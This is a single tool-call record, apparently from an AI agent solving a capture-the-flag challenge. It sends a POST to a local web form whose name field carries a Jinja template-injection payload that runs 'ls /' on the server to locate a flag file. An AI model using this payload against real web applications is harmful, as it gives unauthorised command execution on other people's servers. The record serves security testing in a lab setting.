# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, list root directory to find flag file location","directly_call_identifier":"ssti_ls_root_dir","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"name={{lipsum.__globals__['os'].popen('ls /').read()}}\u0026email=test@test.com\u0026phone=1234567890\u0026experience=5\u0026license=DL123","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32868/submit"}}
```

